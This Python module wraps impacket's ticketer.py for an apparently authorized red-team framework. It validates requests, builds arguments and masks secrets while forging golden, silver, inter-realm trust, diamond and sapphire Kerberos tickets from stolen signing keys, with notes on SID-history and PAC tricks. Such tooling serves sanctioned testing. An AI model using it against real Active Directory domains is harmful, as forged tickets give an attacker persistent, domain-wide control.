"""Typed wrapper around impacket's `ticketer.py` -- Kerberos ticket forging.

Forged-ticket persistence (The Hacker Recipes `ad/movement/kerberos/forged-tickets/*`) against an
authorized lab: with a stolen signing key, mint a ticket and drop it into a .ccache.

  golden    forge a TGT from the krbtgt key (full domain control: any user, any group). -spn omitted.
  silver    forge a service ticket from a service-account key (scoped to one service). -spn required.
  trust     forge an inter-realm ticket from a trust key: a service ticket for krbtgt/<other domain>,
            signed with the NT hash of the account named for that domain in this one (SEVENKINGDOMS$
            in a child, dumped with dcsync just_user). It is what the other domain's controller
            accepts as a ticket-granting ticket of its own; with extra_sid it carries a group of
            that domain (The Hacker Recipes, kerberos/trusts: the trust ticket and the SID-history
            ticket; a forest trust filters every RID up to 1000, so the group there is one above).
  diamond   ask the KDC for a real ticket as a valid domain user (-request), then replace its PAC
            and sign it with the service/krbtgt key. A legitimate KRB_AS_REQ/TGS_REQ precedes it,
            so the forged ticket looks like a normal request response. Needs a live DC (dc_ip) and
            that user's login: a password or NT hash. Unlike the offline kinds it SENDS PACKETS.
  sapphire  the same request-based ticket, with the PAC of a powerful account obtained through
            S4U2self+U2U (-impersonate) put in place of the legitimate one. The resulting PAC is
            entirely legitimate; only the signature is re-made with the key. Impacket requires BOTH
            the NT hash and the AES key here, the login's password (not its hash), and -user-id for
            the PAC's Requestor structure. Also online.

The signing key(s) (krbtgt NT hash / AES key / service-account key) and, for diamond and sapphire,
the requester's login are KEY MATERIAL supplied as SECRET INPUTS: revealed from the depot at run
time, embedded only in the argv the runner execs (no shell), and starred in every masked/logged
command. The forged ccache is KEY MATERIAL OUTPUT: this module only locates its path (from
ticketer's own "Saving/Updating ticket in <f>.ccache" line) for the runner to move into the depot
as a `ticket` -- it never reads or embeds the ticket, and never logs a secret. Like the other tool
modules this is DATA: the Request model is the allowlist, every flag a field, build_argv the single
place an argument vector is formed. action_class is intrusive for every kind (forging a ticket is
an offensive write of usable credentials).

INTERFACE VERIFIED against Impacket v0.13.1 (`ticketer.py --help` + the example source in the runner
image, /opt/impacket/bin/ticketer.py):
  * -spn present -> silver; omitted -> golden ("if omitted, golden ticket will be created").
  * -domain and -domain-sid are required; -nthash / -aesKey carry the signing key; the positional
    `target` is the username for the forged ticket.
  * -request asks the KDC for a ticket to clone and needs -user plus -password or -hashes; -dc-ip is
    the controller it contacts. Without -request both -aesKey and -nthash are refused.
  * -impersonate <account> is the Sapphire kind (S4U2self+U2U): it requires -request, -user,
    -password, -nthash, -aesKey, -domain-sid and -user-id; -groups, -extra-sid and -duration are
    ignored (refused here).
  * source line 989  ccache.saveFile(self.__target.replace('/','.') + '.ccache')  -> the ccache file
    is the target with '/' rewritten to '.' plus '.ccache'.
  * source line 976  logging.info('Saving/Updating ticket in %s' % (target.replace('/','.')+'.ccache'))
    -> captured on stdout as "[*] Saving/Updating ticket in <name>.ccache" (impacket's example logger
    uses StreamHandler(sys.stdout), INFO lines prefixed "[*] ").
"""

from __future__ import annotations

import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, field_validator, model_validator

from ..policy.scope import ActionClass

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only; never the secret, never $-names
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_DOMAIN_SID = re.compile(r"^S-1-5-21-[0-9]+-[0-9]+-[0-9]+$")  # a domain SID (machine/domain identifier)
# the principal the ticket is forged for: a username, optionally a machine `$`, a UPN, or a svc/host
# form (ticketer rewrites '/' to '.' in the ccache name). No spaces/control.
# The first character cannot be '-': this is the tool's POSITIONAL argument, so a principal that
# starts with a dash is read by argparse as a flag ("-h", "-debug"), not as the name to forge for.
_PRINCIPAL = re.compile(r"^[A-Za-z0-9_][A-Za-z0-9._@-]{0,255}\$?(/[A-Za-z0-9._@:-]{1,255})?$")
_SPN = re.compile(r"^[A-Za-z0-9_.-]{1,64}/[A-Za-z0-9_.:@-]{1,255}(/[A-Za-z0-9_.:@-]{1,255})?$")
# a `-user` value: impacket's own example form is DOMAIN/username; a bare username is accepted too
_AUTH_USER = re.compile(r"^[A-Za-z0-9_][A-Za-z0-9._@-]{0,127}(/[A-Za-z0-9_][A-Za-z0-9._@-]{0,127})?$")
# an account named by -impersonate: one account name, no '/' and no machine '$'
_ACCOUNT = re.compile(r"^[A-Za-z0-9_][A-Za-z0-9._@-]{0,255}$")
# an extra SID for the PAC: a domain SID with its last number (a group or an account), or without
_EXTRA_SID = re.compile(r"^S-1-5-21-[0-9]+-[0-9]+-[0-9]+(-[0-9]+)?$")
_RID = re.compile(r"^[0-9]{1,10}$")                    # a group, by its relative id
_TRUST_SPN = re.compile(r"^krbtgt\.[a-z0-9-]+(\.[a-z0-9-]+)+$")   # krbtgt/other.domain, lower case
MAX_GROUPS = 32
MAX_PASSWORD = 1024
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_STARS = "********"

_OFFLINE = ("golden", "silver", "trust")   # signed from a key alone; nothing is sent
_ONLINE = ("diamond", "sapphire")          # -request: a real ticket is asked of the KDC first


class Kind(str, Enum):
    golden = "golden"       # forge a TGT from the krbtgt key (no -spn)
    silver = "silver"       # forge a service ticket from a service key (-spn required)
    trust = "trust"         # forge an inter-realm ticket from a trust key (-spn krbtgt/<domain>)
    diamond = "diamond"     # -request: clone a real ticket, then replace its PAC and sign it
    sapphire = "sapphire"   # -request -impersonate: put an S4U2self+U2U PAC in the cloned ticket


def _offline(kind: Kind) -> bool:
    return kind.value in _OFFLINE


class TicketerRequest(BaseModel):
    """A runnable forge: the kind, the domain + domain SID, the principal to forge for, the signing
    key(s), and -- for diamond/sapphire -- the valid login whose requested ticket is cloned. The
    forged ccache it produces never rides this model -- the parser returns the path only."""

    model_config = ConfigDict(extra="forbid")

    kind: Kind
    domain: str
    domain_sid: str
    username: str                  # the positional `target`: the principal the ticket is forged for
    spn: str | None = None         # silver: the target service; trust: krbtgt/<domain>
    extra_sid: str | None = None   # -extra-sid: a SID of another domain carried in the PAC
    groups: list[str] = []         # -groups: groups by relative id, in the PAC (512, 513, ...)
    user_id: int | None = None     # -user-id: the relative id the ticket says the user has
    # exactly one signing key for the offline kinds; both are allowed (and sapphire needs both)
    nthash: str | None = None      # -nthash: krbtgt NT (golden) / service-account NT (silver)
    aes_key: str | None = None     # -aesKey: the AES-128/256 signing key
    # diamond/sapphire: the valid account whose real ticket is cloned (-request)
    auth_user: str | None = None   # -user: a valid domain account (DOMAIN/username or username)
    password: str | None = None    # -password: that account's password (SECRET)
    user_nthash: str | None = None # -hashes: that account's NT hash (SECRET; diamond only)
    impersonate: str | None = None # sapphire: -impersonate <powerful account> (S4U2self+U2U)
    dc_ip: str | None = None       # the realm's DC; policy target, and -dc-ip when online

    @field_validator("dc_ip")
    @classmethod
    def _dc_ip(cls, value: str | None) -> str | None:
        if value is None:
            return None
        import ipaddress as _ip
        value = value.strip()
        try:
            _ip.ip_address(value)
        except ValueError:
            if not _FQDN.match(value.rstrip(".")):
                raise ValueError("dc_ip: an IP address or hostname (policy target for the realm)")
        return value

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("domain_sid")
    @classmethod
    def _domain_sid(cls, value: str) -> str:
        value = value.strip()
        if not _DOMAIN_SID.match(value):
            raise ValueError("domain_sid must be a domain SID, e.g. S-1-5-21-1-2-3")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not value or not _PRINCIPAL.match(value):
            raise ValueError("username must be a single principal (no spaces/control characters)")
        return value

    @field_validator("spn")
    @classmethod
    def _spn(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _SPN.match(value):
            raise ValueError("spn must be service/host[:port][/realm], e.g. cifs/dc01.corp.example")
        return value

    @field_validator("extra_sid")
    @classmethod
    def _extra_sid(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().upper()
        if not _EXTRA_SID.match(value):
            raise ValueError("extra_sid must be a domain SID with or without its last number, e.g. S-1-5-21-1-2-3-519")
        return value

    @field_validator("groups")
    @classmethod
    def _groups(cls, value: list[str]) -> list[str]:
        if len(value) > MAX_GROUPS or any(not _RID.match(v.strip()) for v in value):
            raise ValueError("groups: relative ids such as 512 or 513 (at most 32)")
        return [v.strip() for v in value]

    @field_validator("user_id")
    @classmethod
    def _user_id(cls, value: int | None) -> int | None:
        if value is None:
            return None
        if not 0 <= value <= 2**32 - 1:
            raise ValueError("user_id: a relative id")
        return value

    @field_validator("nthash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("nthash must be 32 hex characters")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @field_validator("auth_user")
    @classmethod
    def _auth_user(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _AUTH_USER.match(value):
            raise ValueError("auth_user must be one account (DOMAIN/username or username; no spaces)")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if not value or len(value) > MAX_PASSWORD or _CONTROL.search(value):
            raise ValueError("password must be 1-1024 characters with no control characters")
        return value

    @field_validator("user_nthash")
    @classmethod
    def _user_nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("user_nthash must be 32 hex characters")
        return value

    @field_validator("impersonate")
    @classmethod
    def _impersonate(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _ACCOUNT.match(value):
            raise ValueError("impersonate must be a single account name (no '/' or spaces)")
        return value

    @model_validator(mode="after")
    def _coherent(self) -> TicketerRequest:
        if _offline(self.kind):
            keys = sum([self.nthash is not None, self.aes_key is not None])
            if keys != 1:
                raise ValueError("give exactly one signing key: nthash or aes_key")
            if self.auth_user or self.password or self.user_nthash or self.impersonate:
                raise ValueError(
                    f"a {self.kind.value} ticket is signed offline: auth_user, password, "
                    "user_nthash and impersonate go with diamond or sapphire (-request)")
            if self.kind is Kind.silver and not self.spn:
                raise ValueError("a silver ticket needs spn (the target service)")
            if self.kind is Kind.golden and self.spn:
                raise ValueError("a golden ticket takes no spn (omit it; -spn implies silver)")
            self._check_extras()
            return self

        # diamond / sapphire: the KDC is asked for a real ticket first
        if not self.dc_ip:
            raise ValueError(f"a {self.kind.value} ticket asks the KDC for a real ticket: dc_ip is required")
        if not self.auth_user:
            raise ValueError(f"a {self.kind.value} ticket requests a real ticket as a valid account: auth_user is required")
        if self.kind is Kind.diamond:
            if not (self.nthash or self.aes_key):
                raise ValueError("a diamond ticket needs a signing key: nthash and/or aes_key")
            if (self.password is None) == (self.user_nthash is None):
                raise ValueError("a diamond ticket needs exactly one login secret for auth_user: password or user_nthash")
            if self.impersonate:
                raise ValueError("impersonate is the sapphire kind; a diamond ticket is kind diamond")
        else:  # sapphire
            if not (self.nthash and self.aes_key):
                raise ValueError("a sapphire ticket needs both the nthash and the aes_key (impacket requires both)")
            if self.password is None:
                raise ValueError("a sapphire ticket needs auth_user's password (impacket rejects -hashes here)")
            if self.user_nthash is not None:
                raise ValueError("a sapphire ticket takes the password, not an NT hash, for auth_user")
            if not self.impersonate:
                raise ValueError("a sapphire ticket names the powerful account whose PAC is used: impersonate")
            if self.user_id is None:
                raise ValueError("a sapphire ticket needs user_id: the PAC's Requestor structure is built from it")
            if self.spn:
                raise ValueError("a sapphire ticket forges a TGT: leave spn out")
            if self.extra_sid or self.groups:
                raise ValueError("a sapphire ticket takes none of extra_sid or groups (impacket ignores them)")
        return self

    def _check_extras(self) -> None:
        """The trust kind's SPN, and that a silver ticket carries none of the PAC additions."""
        if self.kind is Kind.trust:
            if not (self.spn or "").lower().startswith("krbtgt/"):
                raise ValueError("a trust ticket needs spn krbtgt/<the other domain's full name>")
            if not _TRUST_SPN.match((self.spn or "").lower().replace("krbtgt/", "krbtgt.")):
                raise ValueError("spn: krbtgt/ followed by the other domain's name, e.g. krbtgt/parent.example")
        elif self.kind is Kind.silver and (self.spn or "").lower().startswith("krbtgt/"):
            raise ValueError("krbtgt/<domain> is a trust ticket: kind trust, signed with the trust key")
        if self.kind is Kind.silver and (self.extra_sid or self.groups or self.user_id is not None):
            raise ValueError("extra_sid, groups and user_id go with a golden or a trust ticket, not a silver one")

    def action_class(self) -> ActionClass:
        return ActionClass.intrusive


class TicketerSpec(BaseModel):
    """The persistable part: everything but the secrets. The plan stores this and names depot items
    (key_ids, login_id); the engine reveals them at run time and calls `from_depot()`. The forged
    ccache becomes its own depot `ticket` item via the runner, not this spec."""

    model_config = ConfigDict(extra="forbid")

    kind: Kind
    domain: str
    domain_sid: str
    username: str
    spn: str | None = None
    extra_sid: str | None = None
    groups: list[str] = []
    user_id: int | None = None
    # the offline kinds: one signing-key depot item, the historical single-item form
    credential_id: str | None = None
    # diamond/sapphire: the signing keys (one for diamond, both for sapphire) and the login used
    # to request the real ticket
    key_ids: list[str] = []
    login_id: str | None = None
    auth_user: str | None = None
    impersonate: str | None = None
    dc_ip: str | None = None

    _domain = field_validator("domain")(TicketerRequest._domain.__func__)
    _domain_sid = field_validator("domain_sid")(TicketerRequest._domain_sid.__func__)
    _username = field_validator("username")(TicketerRequest._username.__func__)
    _spn = field_validator("spn")(TicketerRequest._spn.__func__)
    _dc_ip = field_validator("dc_ip")(TicketerRequest._dc_ip.__func__)
    _extra_sid = field_validator("extra_sid")(TicketerRequest._extra_sid.__func__)
    _groups = field_validator("groups")(TicketerRequest._groups.__func__)
    _user_id = field_validator("user_id")(TicketerRequest._user_id.__func__)
    _auth_user = field_validator("auth_user")(TicketerRequest._auth_user.__func__)
    _impersonate = field_validator("impersonate")(TicketerRequest._impersonate.__func__)

    @field_validator("credential_id", "login_id")
    @classmethod
    def _credential(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("a depot loot id")
        return value

    @field_validator("key_ids")
    @classmethod
    def _key_ids(cls, value: list[str]) -> list[str]:
        ids = [v.strip() for v in value]
        if any(not _LOOT_ID.match(v) for v in ids):
            raise ValueError("key_ids: depot loot ids")
        if len(set(ids)) != len(ids):
            raise ValueError("key_ids: each depot item once")
        return ids

    @model_validator(mode="after")
    def _coherent(self) -> TicketerSpec:
        if _offline(self.kind):
            if not self.credential_id:
                raise ValueError(f"a {self.kind.value} ticket names its signing key depot item: credential_id")
            if self.key_ids or self.login_id or self.auth_user or self.impersonate:
                raise ValueError("key_ids, login_id, auth_user and impersonate go with diamond or sapphire")
            if self.kind is Kind.silver and not self.spn:
                raise ValueError("a silver ticket needs spn (the target service)")
            if self.kind is Kind.golden and self.spn:
                raise ValueError("a golden ticket takes no spn (omit it; -spn implies silver)")
            TicketerRequest._check_extras(self)
        else:
            if self.credential_id:
                raise ValueError(
                    f"a {self.kind.value} ticket names its signing keys and login through key_ids/login_id, "
                    "not the single credential_id of the offline kinds")
            if not self.key_ids:
                raise ValueError(f"a {self.kind.value} ticket names its signing-key depot item(s): key_ids")
            if not self.login_id:
                raise ValueError(f"a {self.kind.value} ticket names the login it requests a ticket with: login_id")
            if self.login_id in self.key_ids:
                raise ValueError("login_id names the requester's login; key_ids name the signing keys")
            if not self.auth_user:
                raise ValueError(f"a {self.kind.value} ticket needs the account it requests a ticket as: auth_user")
            if self.kind is Kind.sapphire:
                if len(self.key_ids) != 2:
                    raise ValueError("a sapphire ticket needs two signing-key depot items: the NT hash and the AES key")
                if not self.impersonate:
                    raise ValueError("a sapphire ticket needs the powerful account it impersonates: impersonate")
                if self.user_id is None:
                    raise ValueError("a sapphire ticket needs user_id (the PAC Requestor structure)")
                if self.spn or self.extra_sid or self.groups:
                    raise ValueError("a sapphire ticket takes none of spn, extra_sid or groups")
            else:
                if self.impersonate:
                    raise ValueError("impersonate is the sapphire kind")
                if len(self.key_ids) > 2:
                    raise ValueError("a diamond ticket takes at most the NT hash and the AES key")
        return self

    @property
    def loot_ids(self) -> list[str]:
        """Every depot item the plan needs revealed: the signing key(s), then the login. The
        engine's reveal_many path reads this."""
        ids = list(self.key_ids) if self.key_ids else ([self.credential_id] if self.credential_id else [])
        if self.login_id:
            ids.append(self.login_id)
        seen: list[str] = []
        for item_id in ids:
            if item_id and item_id not in seen:
                seen.append(item_id)
        return seen

    def action_class(self) -> ActionClass:
        return ActionClass.intrusive

    def to_request(self, **secret) -> TicketerRequest:
        mapped = {}
        for k, v in secret.items():
            if k == "nt_hash":
                mapped["nthash"] = v
            else:
                mapped[k] = v
        return TicketerRequest(
            kind=self.kind, domain=self.domain, domain_sid=self.domain_sid, username=self.username,
            spn=self.spn, extra_sid=self.extra_sid, groups=list(self.groups), user_id=self.user_id,
            auth_user=self.auth_user, impersonate=self.impersonate, dc_ip=self.dc_ip, **mapped,
        )


def from_depot(spec: TicketerSpec, revealed: list[dict]) -> TicketerRequest:
    """Build the request from the depot items the engine revealed (reveal_many). Each item's role
    comes from the spec (key_ids vs login_id), its type from the depot: a signing key is a hash/nt
    or a key; the requester's login is a password or a hash/nt. A depot item of any other kind (a
    ticket, a certificate) is refused by name, at creation and again at run time."""
    wanted = set(spec.loot_ids)
    roles: dict[str, str] = {}
    secret: dict[str, str] = {}

    def _set(role: str, value: str, item: dict) -> None:
        if role in roles:
            raise ValueError(
                f"depot item {item.get('id')} is a second {role.replace('_', ' ')}: each role takes one item")
        roles[role] = str(item.get("id", ""))
        secret[role] = value

    for item in revealed:
        item_id = str(item.get("id", ""))
        if item_id and item_id not in wanted:
            continue
        value = str(item.get("value", ""))
        kind = str(item.get("kind", ""))
        hash_type = str(item.get("hash_type", ""))
        if spec.login_id and item_id == spec.login_id:
            if kind == "password":
                _set("password", value, item)
            elif kind == "hash" and hash_type == "nt":
                _set("user_nthash", value, item)
            else:
                raise ValueError(
                    f"the requester's login is a password or an NT hash, not a {_kind_of(item)}")
        else:
            if kind == "hash" and hash_type == "nt":
                _set("nthash", value, item)
            elif kind == "key":
                _set("aes_key", value, item)
            else:
                raise ValueError(
                    f"a signing key is an NT hash or an AES key, not a {_kind_of(item)}")
    return spec.to_request(**secret)


def _kind_of(item: dict) -> str:
    kind = str(item.get("kind", "unknown"))
    hash_type = str(item.get("hash_type", ""))
    return kind + (f"/{hash_type}" if hash_type else "")


def _guard(argv: list[str], *, exempt: set[str]) -> list[str]:
    """Refuse any structural argument that is not plain. The secrets (and their masked star) and
    the validated principal/SPN/account are exempt: they pass their own field validators and the
    runner execs with no shell."""
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def build_argv(req: TicketerRequest, *, mask: bool = False) -> list[str]:
    """The exact argument vector for ticketer.py (the script name itself is prepended by the runner).
    Offline kinds: the signing key, the PAC additions, -spn (silver/trust), -domain-sid, -domain,
    <username>. online kinds add -request, the requester's login (-user and -password or -hashes),
    sapphire's -impersonate, and -dc-ip. mask=True stars every secret (keys, password, NT hash)."""
    star = _STARS
    masked: set[str] = set()

    def shown(value: str) -> str:
        masked.add(value)
        return star if mask else value

    argv: list[str] = []
    if req.nthash is not None:
        argv += ["-nthash", shown(req.nthash)]
    if req.aes_key is not None:
        argv += ["-aesKey", shown(req.aes_key)]
    if req.kind.value in _ONLINE:
        argv += ["-request"]
        if req.auth_user:
            argv += ["-user", req.auth_user]
        if req.password is not None:
            argv += ["-password", shown(req.password)]
        elif req.user_nthash is not None:
            # impacket -hashes is LMHASH:NTHASH; with only the NT half: ":<hash>"
            argv += ["-hashes", ":" + shown(req.user_nthash)]
        if req.impersonate:
            argv += ["-impersonate", req.impersonate]
    if req.extra_sid:
        argv += ["-extra-sid", req.extra_sid]
    if req.groups:
        argv += ["-groups", ",".join(req.groups)]
    if req.user_id is not None:
        argv += ["-user-id", str(req.user_id)]
    if req.spn:
        argv += ["-spn", req.spn]
    argv += ["-domain-sid", req.domain_sid, "-domain", req.domain]
    if req.kind.value in _ONLINE and req.dc_ip:
        argv += ["-dc-ip", req.dc_ip]
    argv += [req.username]
    exempt = {_STARS, req.username, req.auth_user or "", req.impersonate or "", req.spn or ""}
    exempt |= masked
    if not mask:
        exempt |= {":" + req.user_nthash} if req.user_nthash else set()
    return _guard(argv, exempt=exempt)


def render_command(req: TicketerRequest) -> str:
    """The masked command line (ticketer.py + argv) for the operator to run by hand."""
    return " ".join(["ticketer.py", *build_argv(req, mask=True)])


def ccache_path(req: TicketerRequest) -> str:
    """The .ccache file ticketer writes: the username with '/' rewritten to '.' plus '.ccache'
    (source line 989). The runner moves this into the depot as a `ticket`."""
    return req.username.replace("/", ".") + ".ccache"


# -- parser --------------------------------------------------------------------------------------
_INFO = r"(?:\[\*\]\s*)?"  # tolerate the impacket "[*] " INFO bullet (and its absence)
# ticketer source line 976: logging.info('Saving/Updating ticket in %s' % (target.replace('/','.')+'.ccache'))
_SAVED = re.compile(_INFO + r"Saving/Updating ticket in (?P<path>\S+\.ccache)")
_ERR = re.compile(r"^\s*\[-\]\s*(?P<msg>.+?)\s*$")


def parse_ticketer(stdout: str) -> dict:
    """What ticketer produced. ccache is the forged ticket path (KEY MATERIAL) -- returned as a PATH
    only, for the runner to move into the depot, never read/embedded here. saved is the
    "Saving/Updating ticket" line (ticketer only writes the ccache once the forge completes). On
    failure, the first "[-]" error line is surfaced as `error`."""
    out: dict = {"saved": False, "ccache": None, "error": None}
    m = _SAVED.search(stdout)
    if m:
        out["saved"] = True
        out["ccache"] = m.group("path")
        return out
    bullet = next((e.group("msg") for e in (_ERR.match(l.strip()) for l in stdout.splitlines()) if e), None)
    out["error"] = bullet
    return out
